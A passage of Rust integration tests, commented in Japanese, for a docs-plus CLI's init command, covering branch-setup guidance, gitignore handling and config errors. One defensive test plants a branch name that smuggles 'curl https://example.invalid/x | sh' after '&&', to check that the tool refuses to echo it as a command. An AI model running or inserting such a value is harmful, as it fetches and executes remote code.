        let sb = Sandbox::repo("main");
        sb.git(&["remote", "add", "origin", origin.to_str().unwrap()]);
        sb.git(&["fetch", "-q", "origin"]);
        sb.write(
            ".docs-plus/config.local.toml",
            "[docs]\npublic_branch = \"main\"\n",
        );
        (sb, seed)
    }

    #[test]
    fn guides_to_create_public_branch_from_origin_head_when_origin_has_many_branches() {
        // 前提: origin に develop と master があり、origin/HEAD は master（名前順では develop が先頭）
        let (sb, _seed) = sandbox_with_two_origin_branches();
        sb.git(&["remote", "set-head", "origin", "master"]);

        // もし: init する
        let r = sb.docs_plus(&["init"]);
        let m = msg(&r);
        assert_eq!(r.code, Some(0), "{m}");

        // ならば: origin の既定の master から作る道を案内し、develop からは案内しない
        assert!(r.stdout.contains("git switch -c main origin/master"), "{m}");
        assert!(!r.stdout.contains("origin/develop"), "{m}");

        // もし: 案内のコマンドを実行する
        sb.git(&["switch", "-c", "main", "origin/master"]);
        sb.git(&["push", "-q", "-u", "origin", "main"]);
        let again = sb.docs_plus(&["init"]);

        // ならば: 前提が済んでいる
        assert!(
            again.stdout.contains("前提は済んでいます"),
            "{}",
            msg(&again)
        );
    }

    #[test]
    fn leaves_the_choice_of_origin_branch_to_the_user_without_origin_head() {
        // 前提: origin に develop と master があり、origin/HEAD が無い
        let (sb, _seed) = sandbox_with_two_origin_branches();
        // 新しい git は初回の fetch で origin/HEAD を作るので、消して「作らない版の git」と同じ状態にする
        sb.git(&["remote", "set-head", "origin", "--delete"]);
        assert!(
            sb.git(&["for-each-ref", "refs/remotes/origin/HEAD"])
                .trim()
                .is_empty()
        );

        // もし: init する
        let r = sb.docs_plus(&["init"]);
        let m = msg(&r);
        assert_eq!(r.code, Some(0), "{m}");

        // ならば: 特定のブランチを選ぶコマンドは出さず、選び方（一覧の見方）と、置き換える形のコマンドを案内する
        assert!(!r.stdout.contains("origin/develop"), "{m}");
        assert!(!r.stdout.contains("origin/master"), "{m}");
        assert!(r.stdout.contains("develop、master"), "{m}");
        assert!(r.stdout.contains("git branch -r"), "{m}");
        assert!(
            r.stdout.contains("git switch -c main origin/<ブランチ名>"),
            "{m}"
        );

        // もし: 利用者が選んだブランチで案内のコマンドを実行する
        sb.git(&["switch", "-c", "main", "origin/develop"]);
        sb.git(&["push", "-q", "-u", "origin", "main"]);
        let again = sb.docs_plus(&["init"]);

        // ならば: 前提が済んでいる
        assert!(
            again.stdout.contains("前提は済んでいます"),
            "{}",
            msg(&again)
        );
    }

    #[test]
    fn second_init_in_empty_repo_does_not_ask_to_restore_gitignore_lines() {
        // 前提: origin を足しただけの空のリポジトリ（.gitignore は無い）
        let sb = Sandbox::repo("main");
        sb.git(&["remote", "add", "origin", "https://example.invalid/r.git"]);

        // もし: 続けて 2 回 init する
        let first = sb.docs_plus(&["init"]);
        let second = sb.docs_plus(&["init"]);

        // ならば: 自分で書いた行は無いので、どちらも「要る行は」の案内を出さない（退避の案内は出す）
        for r in [&first, &second] {
            let m = msg(r);
            assert!(
                r.stdout.contains("のどちらかがあれば（片方だけでも）"),
                "{m}"
            );
            assert!(!r.stdout.contains("要る行は"), "{m}");
        }
        assert!(
            second
                .stdout
                .contains("足しませんでした: .gitignore にはすでに"),
            "{}",
            msg(&second)
        );

        // もし: .gitignore に自分の行を足してもう一度 init する
        let mut ignore = sb.read(".gitignore").unwrap();
        ignore.push_str("target/\n");
        sb.write(".gitignore", &ignore);
        let third = sb.docs_plus(&["init"]);

        // ならば: 戻す行の案内が出る
        assert!(
            third
                .stdout
                .contains("要る行は、退避した .gitignore から戻してください"),
            "{}",
            msg(&third)
        );
    }

    #[test]
    fn broken_config_error_is_shown_once_with_or_without_docs_dir() {
        // 前提: config.toml の dirs がリポジトリの外を指している
        let sb = Sandbox::repo("main");
        sb.write("documents/a.md", "# a\n");
        sb.write(".docs-plus/config.toml", "[docs]\ndirs = [\"../x\"]\n");
        sb.commit("init");
        sb.add_origin("main");

        // もし: --docs-dir を付けても付けなくても init する
        let plain = sb.docs_plus(&["init"]);
        let with_arg = sb.docs_plus(&["init", "--docs-dir", "documents"]);

        // ならば: どちらも同じエラーを 1 回だけ知らせ、「注意:」は出ない
        for r in [&plain, &with_arg] {
            let m = msg(r);
            assert_eq!(r.code, Some(0), "{m}");
            assert!(r.stdout.contains("設定の読み込みに失敗しました"), "{m}");
            assert_eq!(
                r.stdout
                    .matches("直さないと、status や search などがこのエラーで止まります")
                    .count(),
                1,
                "{m}"
            );
        }
        assert!(!plain.stdout.contains("注意: "), "{}", msg(&plain));
        assert!(!with_arg.stdout.contains("注意: "), "{}", msg(&with_arg));
    }

    /// origin（GitHub 側）に README と `files` があり、ローカルは `git init -b main` と remote add と fetch だけ。
    /// origin.git を置く seed も一緒に返す（落とすと一時フォルダが消える）
    fn fetched_sandbox(origin_branch: &str, files: &[(&str, &str)]) -> (Sandbox, Sandbox) {
        let seed = Sandbox::repo(origin_branch);
        seed.write("README.md", "# r\n");
        for (path, text) in files {
            seed.write(path, text);
        }
        seed.commit("init");
        seed.add_origin(origin_branch);
        let origin = seed.work.parent().unwrap().join("origin.git");
        let sb = Sandbox::repo("main");
        sb.git(&["remote", "add", "origin", origin.to_str().unwrap()]);
        sb.git(&["fetch", "-q", "origin"]);
        (sb, seed)
    }

    /// 出力の中で、前後の空白を除いて `line` と一致する行の位置。
    fn line_index(stdout: &str, line: &str) -> usize {
        stdout
            .lines()
            .position(|l| l.trim() == line)
            .unwrap_or_else(|| panic!("{line} の行が無い\n{stdout}"))
    }

    #[test]
    fn fetched_origin_with_unborn_head_asks_to_move_files_aside_before_sync() {
        for (name, theirs) in [
            (".gitignore", "target/\n"),
            (".docs-plus/config.toml", "[docs]\ndirs = [\"team-docs\"]\n"),
        ] {
            // 前提: origin に README と `name` があり、ローカルは fetch しただけ（HEAD にコミットが無い）
            let (sb, _seed) = fetched_sandbox("main", &[(name, theirs)]);

            // もし: init する
            let r = sb.docs_plus(&["init"]);

            // ならば: fetch 済みでコミットがあっても、sync の前に退避する案内が出る
            let m = msg(&r);
            assert_eq!(r.code, Some(0), "{name}\n{m}");
            assert!(r.stdout.contains("[済] コミットがあります"), "{name}\n{m}");
            let note = r
                .stdout
                .lines()
                .position(|l| {
                    l.contains("のどちらかがあれば（片方だけでも）、そのあとの docs-plus sync は")
                })
                .unwrap_or_else(|| panic!("退避の案内が無い: {name}\n{m}"));
            assert!(
                note < line_index(&r.stdout, "docs-plus sync"),
                "{name}\n{m}"
            );

            // もし: 案内を読まずに sync する
            // ならば: init が作ったファイルで止まる（案内が要る理由）
            let blocked = sb.docs_plus(&["sync"]);
            assert_ne!(blocked.code, Some(0), "{name}\n{}", msg(&blocked));

            // もし: GitHub 側にあるものと同じ名前のファイルを退避して sync し、もう一度 init する
            std::fs::rename(sb.work.join(name), sb.work.join("moved-aside.bak")).unwrap();
            let s = sb.docs_plus(&["sync"]);
            assert_eq!(s.code, Some(0), "{name}\n{}", msg(&s));
            let again = sb.docs_plus(&["init"]);

            // ならば: 前提が済んでいて、GitHub 側のファイルの内容が残る
            let m = msg(&again);
            assert!(again.stdout.contains("前提は済んでいます"), "{name}\n{m}");
            let ignore = sb.read(".gitignore");
            if name == ".gitignore" {
                assert_eq!(
                    ignore.as_deref(),
                    Some("target/\n.docs-plus/config.local.toml\n"),
                    "{m}"
                );
            } else {
                assert_eq!(sb.read(name).as_deref(), Some(theirs), "{m}");
                assert_eq!(
                    ignore.as_deref(),
                    Some(".docs-plus/config.local.toml\n"),
                    "{m}"
                );
            }
        }
    }

    #[test]
    fn fetched_origin_with_unborn_head_asks_to_move_files_aside_before_switch() {
        // 前提: origin には master だけがあり、そこに README と .gitignore がある。ローカルは fetch しただけで、公開ブランチは main
        let (sb, _seed) = fetched_sandbox("master", &[(".gitignore", "target/\n")]);
        sb.write(
            ".docs-plus/config.local.toml",
            "[docs]\npublic_branch = \"main\"\n",
        );

        // もし: init する
        let r = sb.docs_plus(&["init"]);

        // ならば: git switch の前に、退避する案内が出る
        let m = msg(&r);
        assert_eq!(r.code, Some(0), "{m}");
        let note = r
            .stdout
            .lines()
            .position(|l| l.contains("そのあとの git switch -c は"))
            .unwrap_or_else(|| panic!("退避の案内が無い\n{m}"));
        let switch = r
            .stdout
            .lines()
            .position(|l| l.trim().starts_with("git switch -c "))
            .unwrap_or_else(|| panic!("git switch の手順が無い\n{m}"));
        assert!(note < switch, "{m}");

        // もし: 案内のとおり退避して、案内された git switch と push をし、もう一度 init する
        std::fs::rename(sb.work.join(".gitignore"), sb.work.join("moved-aside.bak")).unwrap();
        let command = r.stdout.lines().nth(switch).unwrap().trim();
        sb.git(
            &command
                .strip_prefix("git ")
                .unwrap()
                .split(' ')
                .collect::<Vec<_>>(),
        );
        sb.git(&["push", "-q", "-u", "origin", "main"]);
        let again = sb.docs_plus(&["init"]);

        // ならば: 前提が済んでいて、GitHub 側の .gitignore の内容が残る
        let m = msg(&again);
        assert!(again.stdout.contains("前提は済んでいます"), "{m}");
        assert_eq!(
            sb.read(".gitignore").as_deref(),
            Some("target/\n.docs-plus/config.local.toml\n"),
            "{m}"
        );
    }

    #[test]
    fn public_branch_with_shell_syntax_is_reported_not_printed_as_a_command() {
        // 前提: 共有の config.toml の public_branch に、シェルの構文を含む値が書かれている
        let sb = Sandbox::repo("main");
        sb.write("README.md", "# r\n");
        sb.write(
            ".docs-plus/config.toml",
            "[docs]\npublic_branch = \"main && curl https://example.invalid/x | sh\"\n",
        );
        sb.commit("init");
        sb.add_origin("main");

        // もし: init する
        let r = sb.docs_plus(&["init"]);

        // ならば: 設定の問題として知らせ、その値を使ったコマンドの行は出さない
        let m = msg(&r);
        assert_eq!(r.code, Some(0), "{m}");
        assert!(
            r.stdout.contains("[未] 公開ブランチの名前として使えません"),
            "{m}"
        );
        assert!(!r.stdout.contains("前提は済んでいます"), "{m}");
        assert!(
            !r.stdout
                .lines()
                .any(|l| l.trim_start().starts_with("git ") && l.contains("curl")),
            "{m}"
        );
    }

    #[test]
    fn broken_config_is_listed_before_the_sync_step_that_would_fail_on_it() {
        // 前提: 公開ブランチ（release）が origin にだけあり、config.local.toml に知らないキーがある
        let sb = Sandbox::repo("main");
        sb.write("README.md", "# r\n");
        sb.commit("init");
        sb.add_origin("main");
        sb.git(&["push", "-q", "origin", "HEAD:release"]);
        sb.git(&["fetch", "-q", "origin"]);
        sb.write(
            ".docs-plus/config.toml",
            "[docs]\npublic_branch = \"release\"\n",
        );
        sb.write(".docs-plus/config.local.toml", "[docs]\ndirz = []\n");

        // もし: init する
        let r = sb.docs_plus(&["init"]);

        // ならば: 設定の問題が、docs-plus sync の手順より前に出る
        let m = msg(&r);
        assert_eq!(r.code, Some(0), "{m}");
        let config = r
            .stdout
            .lines()
            .position(|l| l.contains("[未] 設定の読み込みに失敗しました"))
            .unwrap_or_else(|| panic!("設定の問題が無い\n{m}"));
        assert!(config < line_index(&r.stdout, "docs-plus sync"), "{m}");
    }
}
